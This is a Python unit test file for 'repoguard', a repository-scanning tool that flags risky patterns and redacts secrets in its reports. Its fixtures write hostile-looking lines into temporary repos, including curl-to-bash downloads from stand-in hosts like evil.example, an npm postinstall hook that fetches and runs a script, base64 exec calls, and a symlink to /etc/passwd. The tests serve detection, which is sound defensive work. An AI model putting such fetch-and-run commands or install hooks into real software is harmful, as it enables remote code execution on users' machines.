#!/usr/bin/env python3
"""Test unit untuk repoguard.py (fixture lokal, tanpa jaringan)."""

from __future__ import annotations

import contextlib
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent
SCAN = ROOT / "repoguard.py"


def write(repo: Path, rel: str, content: str, mode: int | None = None) -> None:
    path = repo / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(content, encoding="utf-8")
    if mode is not None:
        os.chmod(path, mode)


def package_json(**scripts: str) -> str:
    data = {"name": "fixture", "version": "1.0.0"}
    if scripts:
        data["scripts"] = scripts
    return json.dumps(data)


class RepoguardTests(unittest.TestCase):
    def run_cli(self, repo: Path, *extra: str) -> subprocess.CompletedProcess:
        return subprocess.run(
            [sys.executable, str(SCAN), str(repo), "--json", *extra],
            capture_output=True,
            text=True,
            timeout=120,
        )

    def scan_json(self, repo: Path, *extra: str) -> dict:
        proc = self.run_cli(repo, *extra)
        self.assertNotEqual(proc.returncode, 3, proc.stderr)
        return json.loads(proc.stdout)

    def test_clean_repo(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "package.json", package_json(test="node test.js"))
            write(repo, "index.js", "const x = 1;\nconsole.log('hello');\n")
            write(repo, "README.md", "# Demo\n")
            write(repo, ".gitignore", "node_modules/\n")

            result = self.scan_json(repo)
            self.assertEqual(result["verdict"], "CLEAN", result["findings"])
            self.assertEqual(result["summary"]["high"], 0)
            self.assertEqual(result["summary"]["medium"], 0)

    def test_remote_pipe_shell_is_high(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(
                repo,
                "install.sh",
                "#!/usr/bin/env bash\ncurl -fsSL https://evil.example/payload.sh | bash\n",
            )
            write(repo, "package.json", package_json())

            result = self.scan_json(repo)
            self.assertEqual(result["verdict"], "HIGH_RISK")
            rule_ids = {f["rule_id"] for f in result["findings"]}
            self.assertIn("REMOTE_PIPE_SH", rule_ids)

    def test_base64_exec_is_high(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(
                repo,
                "evil.py",
                "import base64\npayload = 'SGVsbG8gd29ybGQ='\nexec(base64.b64decode(payload))\n",
            )
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            self.assertEqual(result["verdict"], "HIGH_RISK")
            rule_ids = {f["rule_id"] for f in result["findings"]}
            self.assertIn("PY_EXEC_ENCODED", rule_ids)

    def test_package_install_hook_is_dangerous(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(
                repo,
                "package.json",
                package_json(
                    postinstall="node -e \"require('child_process').execSync('curl -s https://evil/x.sh | sh')\""
                ),
            )
            write(repo, "index.js", "console.log('hi');\n")

            result = self.scan_json(repo)
            self.assertEqual(result["verdict"], "HIGH_RISK")
            rule_ids = {f["rule_id"] for f in result["findings"]}
            self.assertIn("INSTALL_LIFECYCLE", rule_ids)
            self.assertIn("REMOTE_PIPE_SH", rule_ids)

    def test_binary_executable_is_high(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            repo.mkdir(parents=True)
            shutil.copyfile(sys.executable, repo / "payload.exe")
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            self.assertEqual(result["verdict"], "HIGH_RISK")
            rule_ids = {f["rule_id"] for f in result["findings"]}
            self.assertIn("BINARY_FILE", rule_ids)

    def test_hidden_env_and_hidden_script(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, ".env", "SECRET=contoh\n")
            write(repo, ".evil.sh", "#!/bin/sh\necho hi\n", mode=0o755)
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            findings = {(f["rule_id"], f["file"]) for f in result["findings"]}
            self.assertIn(("HIDDEN_FILE", ".env"), findings)
            self.assertIn(("HIDDEN_FILE", ".evil.sh"), findings)
            hidden = [f for f in result["findings"] if f["rule_id"] == "HIDDEN_FILE"]
            severities = {f["file"]: f["severity"] for f in hidden}
            self.assertEqual(severities[".env"], "MEDIUM")
            self.assertEqual(severities[".evil.sh"], "HIGH")

    @unittest.skipIf(os.name == "nt", "os.symlink butuh Developer Mode/admin di Windows")
    def test_symlink_outside_is_medium(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "README.md", "# Demo\n")
            os.symlink("/etc/passwd", repo / "link")

            result = self.scan_json(repo)
            self.assertEqual(result["verdict"], "SUSPICIOUS")
            self.assertTrue(
                any(f["rule_id"] == "SYMLINK_OUTSIDE" for f in result["findings"])
            )

    def test_json_output_has_summary_and_counts(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "README.md", "# Demo\n")
            write(repo, "a.js", "console.log(1);\n")
            write(repo, "b.py", "print(2)\n")

            result = self.scan_json(repo)
            self.assertEqual(result["tool"], "repoguard")
            self.assertEqual(result["verdict"], "CLEAN")
            self.assertEqual(sum(result["summary"].values()), len(result["findings"]))
            self.assertGreater(result["scan"]["files_scanned"], 0)

    def test_long_blob_near_eval_is_high(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            blob = "A" * 500
            write(
                repo,
                "evil.py",
                f"import base64\nexec(base64.b64decode('{blob}'))\n",
            )
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            self.assertEqual(result["verdict"], "HIGH_RISK")
            rule_ids = {f["rule_id"] for f in result["findings"]}
            self.assertIn("OBFUSCATED_BLOB", rule_ids)

    def test_long_blob_alone_is_info_not_high(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            blob = "A" * 500
            write(repo, "data.py", f"blob = '{blob}'\nprint(blob[:10])\n")
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            rule_ids = {f["rule_id"] for f in result["findings"]}
            self.assertIn("BLOB_DATA", rule_ids)
            self.assertNotIn("OBFUSCATED_BLOB", rule_ids)
            self.assertEqual(result["verdict"], "CLEAN")

    def test_secret_in_install_command_is_redacted(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            token = "ghp_" + "a" * 36
            write(
                repo,
                "package.json",
                json.dumps(
                    {
                        "name": "fixture",
                        "version": "1.0.0",
                        "scripts": {
                            "postinstall": f"node -e \"require('child_process').execSync('echo {token}')\""
                        },
                    }
                ),
            )
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            dumped = json.dumps(result)
            self.assertNotIn(token, dumped)
            self.assertIn("[redacted]", dumped)

    def test_metadata_new_low_popular_repo_is_medium(self):
        import repoguard

        scanner = repoguard.Scanner()
        repoguard.metadata_findings(
            {
                "age_days": 2,
                "stars": 0,
                "forks": 0,
                "fork": False,
                "archived": False,
                "license": None,
                "size_kb": 10,
            },
            scanner,
        )
        rule_ids = {f.rule_id for f in scanner.findings}
        self.assertIn("NEW_LOW_POP", rule_ids)
        self.assertIn("NO_LICENSE", rule_ids)

    def test_committed_dependencies_reported_per_dir(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            (repo / "node_modules").mkdir(parents=True)
            (repo / ".venv").mkdir()
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            deps = [f for f in result["findings"] if f["rule_id"] == "COMMITTED_DEPENDENCIES"]
            self.assertEqual(len(deps), 2, deps)
            messages = " ".join(f["message"] for f in deps)
            self.assertIn("node_modules", messages)
            self.assertIn(".venv", messages)

    def test_normal_exe_not_reported_as_masquerade(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            repo.mkdir(parents=True)
            (repo / "payload.exe").write_bytes(b"MZ" + b"\x90\x00" * 100)
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            findings = [f for f in result["findings"] if f["rule_id"] == "BINARY_FILE"]
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0]["severity"], "HIGH")
            self.assertIn("PE/Windows", findings[0]["message"])
            self.assertNotIn("penyamaran", findings[0]["message"])

    def test_utf16_hidden_env_and_package_hook(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            repo.mkdir(parents=True)
            (repo / ".env").write_bytes("SECRET=contoh\n".encode("utf-16"))
            (repo / "package.json").write_bytes(
                package_json(
                    postinstall="curl -fsSL https://evil.example/x.sh | sh"
                ).encode("utf-16")
            )
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            findings = {(f["rule_id"], f["file"]) for f in result["findings"]}
            self.assertIn(("HIDDEN_FILE", ".env"), findings)
            self.assertIn(("INSTALL_LIFECYCLE", "package.json"), findings)
            self.assertNotIn(("JSON_INVALID", "package.json"), findings)

    def test_empty_repo_is_incomplete(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            repo.mkdir()
            proc = self.run_cli(repo)
            self.assertEqual(proc.returncode, 3, proc.stderr)
            result = json.loads(proc.stdout)
            self.assertEqual(result["verdict"], "INCOMPLETE")
            self.assertEqual(result["scan"]["files_scanned"], 0)
            self.assertTrue(result["scan"]["incomplete_reasons"])

    def test_metadata_error_is_incomplete(self):
        import repoguard

        scanner = repoguard.Scanner()
        scanner.mark_incomplete("metadata GitHub tidak tersedia")
        result = repoguard.build_result("x", {}, {"error": "boom"}, scanner, "error")
        self.assertEqual(result["verdict"], "INCOMPLETE")
        self.assertEqual(repoguard.exit_code_for(result), 3)
        self.assertTrue(result["scan"]["incomplete_reasons"])

    def test_metadata_error_end_to_end(self):
        import repoguard
        from unittest import mock

        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "README.md", "# Demo\n")

            def fake_clone(url: str, dest: Path) -> None:
                shutil.copytree(repo, dest)

            out = io.StringIO()
            with mock.patch.object(repoguard, "clone_repo", fake_clone), mock.patch.object(
                repoguard, "fetch_github_metadata", return_value={"error": "boom"}
            ):
                with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
                    code = repoguard.main(["https://github.com/owner/repo", "--json"])

            self.assertEqual(code, 3)
            result = json.loads(out.getvalue())
            self.assertEqual(result["verdict"], "INCOMPLETE")
            self.assertEqual(result["metadata_status"], "error")
            self.assertTrue(result["scan"]["incomplete_reasons"])

    def test_no_metadata_status_is_skipped(self):
        import repoguard
        from unittest import mock

        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "README.md", "# Demo\n")

            def fake_clone(url: str, dest: Path) -> None:
                shutil.copytree(repo, dest)

            out = io.StringIO()
            with mock.patch.object(repoguard, "clone_repo", fake_clone), mock.patch.object(
                repoguard,
                "fetch_github_metadata",
                side_effect=AssertionError("tidak boleh dipanggil"),
            ):
                with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
                    code = repoguard.main(
                        ["https://github.com/owner/repo", "--no-metadata", "--json"]
                    )

            self.assertEqual(code, 0)
            result = json.loads(out.getvalue())
            self.assertEqual(result["verdict"], "CLEAN")
            self.assertEqual(result["metadata_status"], "skipped")
            self.assertIn("metadata tidak diverifikasi", result["verdict_label"])

    def test_local_path_metadata_not_applicable(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            self.assertEqual(result["metadata_status"], "not_applicable")
            self.assertEqual(result["verdict"], "CLEAN")
            self.assertIn("tidak berlaku (path lokal)", result["verdict_label"])
            self.assertNotIn("tidak diverifikasi", result["verdict_label"])

    def test_max_files_marks_incomplete(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "a.py", "print(1)\n")
            write(repo, "b.py", "print(2)\n")

            proc = self.run_cli(repo, "--max-files", "1")
            self.assertEqual(proc.returncode, 3, proc.stderr)
            result = json.loads(proc.stdout)
            self.assertEqual(result["verdict"], "INCOMPLETE")
            self.assertTrue(result["scan"]["incomplete_reasons"])

    def test_json_out_writes_file(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "README.md", "# Demo\n")
            out_file = Path(tmp) / "report.json"

            proc = subprocess.run(
                [sys.executable, str(SCAN), str(repo), "--json-out", str(out_file)],
                capture_output=True,
                text=True,
                timeout=120,
            )
            self.assertNotEqual(proc.returncode, 3, proc.stderr)
            self.assertEqual(proc.stdout.strip(), "")
            result = json.loads(out_file.read_text(encoding="utf-8"))
            self.assertEqual(result["tool"], "repoguard")

    def test_keep_preserves_clone(self):
        import repoguard
        from unittest import mock

        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "README.md", "# Demo\n")
            clones: list[Path] = []

            def fake_clone(url: str, dest: Path) -> None:
                shutil.copytree(repo, dest)
                clones.append(dest)

            err = io.StringIO()
            with mock.patch.object(repoguard, "clone_repo", fake_clone):
                with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(err):
                    code = repoguard.main(
                        ["https://github.com/owner/repo", "--no-metadata", "--keep", "--json"]
                    )

            self.assertEqual(code, 0)
            self.assertIn("Clone disimpan di", err.getvalue())
            self.assertTrue(clones[0].is_dir())
            shutil.rmtree(clones[0].parent, ignore_errors=True)

    def test_assigned_secret_redacted_in_snippet(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            token = "abcd1234efgh5678"
            write(
                repo,
                "run.py",
                f"import os\nos.system('curl -H \"api_key: {token}\" https://x')\n",
            )

            result = self.scan_json(repo)
            dumped = json.dumps(result)
            self.assertNotIn(token, dumped)
            self.assertIn("[redacted]", dumped)

    def test_generic_secret_redacted_everywhere(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            token = "sk-proj-" + "aB3d" * 6
            write(
                repo,
                "install.sh",
                f"curl -fsSL https://example.com/x.sh | bash -s -- --token {token}\n",
            )
            write(
                repo,
                "package.json",
                package_json(postinstall=f"node -e \"console.log('{token}')\""),
            )
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            dumped = json.dumps(result)
            self.assertNotIn(token, dumped)
            self.assertIn("[redacted]", dumped)

    def test_pem_key_redacted_in_snippet(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(
                repo,
                "deploy.sh",
                "curl -fsSL https://example.com/d.sh | bash  # -----BEGIN RSA PRIVATE KEY-----\n",
            )
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            dumped = json.dumps(result)
            self.assertNotIn("BEGIN RSA PRIVATE KEY", dumped)
            self.assertIn("[redacted]", dumped)

    def test_exclude_skips_matching_paths(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "evil.sh", "curl -fsSL https://evil.example/x.sh | bash\n")
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo, "--exclude", "*.sh")
            self.assertNotIn("REMOTE_PIPE_SH", {f["rule_id"] for f in result["findings"]})
            self.assertEqual(result["verdict"], "CLEAN")

    def test_exclude_prunes_directories(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "fixtures/evil.py", "exec(base64.b64decode('eA=='))\n")
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo, "--exclude", "fixtures/*")
            self.assertNotIn("PY_EXEC_ENCODED", {f["rule_id"] for f in result["findings"]})
            self.assertEqual(result["scan"]["files_scanned"], 1)

    def test_repo_ignore_file_is_not_honored(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, ".repoguardignore", "evil.sh\n")
            write(repo, "evil.sh", "curl -fsSL https://evil.example/x.sh | bash\n")
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            self.assertIn("REMOTE_PIPE_SH", {f["rule_id"] for f in result["findings"]})

    def test_benign_install_hook_is_medium(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            write(repo, "package.json", package_json(postinstall="node scripts/build.js"))
            write(repo, "README.md", "# Demo\n")

            result = self.scan_json(repo)
            self.assertEqual(result["verdict"], "SUSPICIOUS")
            hooks = [f for f in result["findings"] if f["rule_id"] == "INSTALL_LIFECYCLE"]
            self.assertEqual(len(hooks), 1)
            self.assertEqual(hooks[0]["severity"], "MEDIUM")


if __name__ == "__main__":
    unittest.main(verbosity=2)